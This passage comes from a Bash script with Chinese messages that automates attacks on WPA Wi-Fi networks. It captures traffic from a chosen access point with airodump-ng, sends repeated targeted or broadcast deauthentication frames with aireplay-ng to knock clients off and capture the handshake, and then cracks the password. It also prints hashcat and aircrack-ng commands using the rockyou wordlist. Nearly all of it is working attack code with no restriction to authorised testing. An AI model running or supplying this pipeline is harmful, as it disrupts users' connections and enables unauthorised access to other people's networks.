        for mac in $NEW_CLIENT_LIST; do
            if [[ " ${TARGET_CLIENT_LIST} " != *" $mac "* ]]; then
                TARGET_CLIENT_LIST+=" $mac"
            fi
        done
        if [[ $((NEW_CLIENTS + NEW_PROBES)) -gt $((CLIENTS + PROBES)) ]]; then
            CLIENTS="$NEW_CLIENTS"
            PROBES="$NEW_PROBES"
        fi
    else
        echo "[!] 定向扫描未生成 CSV"
    fi

    if [[ $((CLIENTS + PROBES)) -eq 0 ]]; then
        echo "[!] 警告: 定向扫描后仍未检测到客户端。"
        if [[ -z "$TARGET_SSID" ]]; then
            read -rp "    仍要继续抓包吗？[y/N]: " confirm < /dev/tty
            if [[ "$confirm" != "y" && "$confirm" != "Y" ]]; then
                exit 0
            fi
        else
            echo "    将继续抓包，并通过 Deauth 尝试刺激客户端重连。"
        fi
    fi

    # 过滤本机非监听接口 MAC
    TARGET_CLIENTS_ARR=()
    for mac in $TARGET_CLIENT_LIST; do
        [[ -z "$mac" ]] && continue
        if [[ " $OWN_MACS " == *" $mac "* ]]; then
            echo "[!] 跳过本机接口 MAC $mac（避免断开当前 SSH/网络）"
            continue
        fi
        TARGET_CLIENTS_ARR+=("$mac")
    done

    # 锁信道
    iw dev "$MON_IFACE" set channel "$BEST_CHANNEL" 2>/dev/null || true

    CAPTURE_BASE="${SESSION_DIR}/capture_${BEST_BSSID//:/_}_${TIMESTAMP}"
    echo "[*] 锁定信道 $BEST_CHANNEL，开始抓包..."
    airodump-ng --bssid "$BEST_BSSID" -c "$BEST_CHANNEL" -w "$CAPTURE_BASE" --write-interval 1 -u 1 "$MON_IFACE" >/dev/null 2>&1 &
    CAPTURE_PID=$!
    sleep 5

    for attempt in $(seq 1 $MAX_RETRIES); do
        [[ $INTERRUPTED -eq 1 ]] && break
        echo ""
        echo "[*] 尝试 $attempt/$MAX_RETRIES：发送定向 Deauth..."

        if [[ ${#TARGET_CLIENTS_ARR[@]} -gt 0 ]]; then
            for mac in "${TARGET_CLIENTS_ARR[@]}"; do
                echo "[*] -> Deauth 定向客户端 $mac"
                aireplay-ng -D --deauth "$DEAUTH_COUNT" -a "$BEST_BSSID" -c "$mac" "$MON_IFACE" >/dev/null 2>&1 || true
                sleep 1
            done
        else
            echo "[!] 无可用的外部客户端 MAC，发送广播 Deauth（可能被客户端忽略）"
            echo "    注意: 如果目标上有本机 wlan0，可能断开当前 SSH。"
            aireplay-ng -D --deauth "$DEAUTH_COUNT" -a "$BEST_BSSID" "$MON_IFACE" >/dev/null 2>&1 || true
        fi

        for sub in 1 2 3 4; do
            sleep 3
            [[ $INTERRUPTED -eq 1 ]] && break
            if [[ -f "${CAPTURE_BASE}-01.cap" ]] && has_handshake "$BEST_BSSID" "${CAPTURE_BASE}-01.cap"; then
                echo "[+] 握手捕获成功！"
                CAPTURED=1
                break
            fi
        done

        [[ $CAPTURED -eq 1 || $INTERRUPTED -eq 1 ]] && break
        echo "[*] 尚未捕获到握手，继续..."
    done

    stop_airodump_clean "$CAPTURE_PID"

    if [[ -f "${CAPTURE_BASE}-01.cap" ]]; then
        CAP_FILE="${CAPTURE_BASE}-01.cap"
    fi
    save_meta "$SESSION_DIR"
else
    echo "[*] 已有有效握手，跳过扫描抓包，直接进入破解/续解。"
fi

if [[ $INTERRUPTED -eq 1 ]]; then
    echo ""
    echo "[!] 用户中断。已保存的信息保留在会话目录: $SESSION_DIR"
    echo "    重启脚本后可选择恢复该 SSID。"
    exit 130
fi

# ============================================================
# 结果汇总与破解
# ============================================================
echo ""
echo "=========================================="
if [[ $CAPTURED -eq 1 && -n "${CAP_FILE:-}" && -f "$CAP_FILE" ]]; then
    echo "  握手捕获成功 / 使用已有握手"
    echo "=========================================="
    echo "目标 ESSID : $BEST_SSID"
    echo "目标 BSSID : $BEST_BSSID"
    echo "信道       : $BEST_CHANNEL"
    echo "已关联客户端: $CLIENTS  Probe: $PROBES"
    echo "捕获文件   : $CAP_FILE"
    echo "会话目录   : $SESSION_DIR"
    echo "会话日志   : $SESSION_DIR/run.log"
    echo ""

    if wpa_crack_smart "$CAP_FILE" "$BEST_SSID" "$BEST_BSSID" "$MYKEY_DIR" "$SESSION_DIR"; then
        echo ""
        echo "[+] 破解完成，密码见上方。"
        echo "[*] 密码文件: $SESSION_DIR/cracked_password.txt"
    else
        echo ""
        echo "[!] 智能破解未成功。后续建议："
        echo "  1. 把更多字典放入 ${MYKEY_DIR}/ 后重跑或恢复："
        echo "     sudo $0 $MON_IFACE '$BEST_SSID'"
        echo "  2. 传到性能更强的电脑，用 hashcat + GPU："
        echo "     hcxpcapngtool -o hash.hc22000 ${CAP_FILE}"
        echo "     hashcat -m 22000 hash.hc22000 rockyou.txt"
    fi
    echo "=========================================="
else
    echo "  未能捕获有效握手"
    echo "=========================================="
    echo "捕获文件（可能不完整）: ${CAP_FILE:-无}"
    echo "已关联客户端: $CLIENTS  Probe: $PROBES"
    echo "已尝试的客户端 MAC: ${TARGET_CLIENTS_ARR[*]:-无（仅广播）}"
    echo "会话目录: $SESSION_DIR"
    echo "建议:"
    echo "  - 确认外部客户端在线且活跃（手机/电脑产生流量）"
    echo "  - 手动定向测试："
    echo "    sudo aireplay-ng -D --deauth 10 -a $BEST_BSSID -c <客户端MAC> $MON_IFACE"
    echo "  - 若目标启用了 PMF/WPA3，Deauth 可能无效"
    echo "=========================================="
fi

echo ""
echo "[*] 会话目录内容 (${SESSION_DIR}):"
ls -la "$SESSION_DIR"

echo ""
echo "[*] 字典目录内容 (${MYKEY_DIR}):"
ls -la "$MYKEY_DIR"

echo ""
echo "[*] 下次继续/恢复："
echo "    sudo $0 $MON_IFACE '$BEST_SSID'"
echo ""
echo "[*] 离线破解示例（需将字典放到 wps_pp/mykey/）："
echo "    aircrack-ng -w ${MYKEY_DIR}/rockyou.txt ${CAP_FILE:-<捕获文件>}"
echo ""
echo "[*] 如需恢复 ${MON_IFACE} 为 managed 模式:"
echo "    sudo ip link set $MON_IFACE down"
echo "    sudo iw dev $MON_IFACE set type managed"
echo "    sudo ip link set $MON_IFACE up"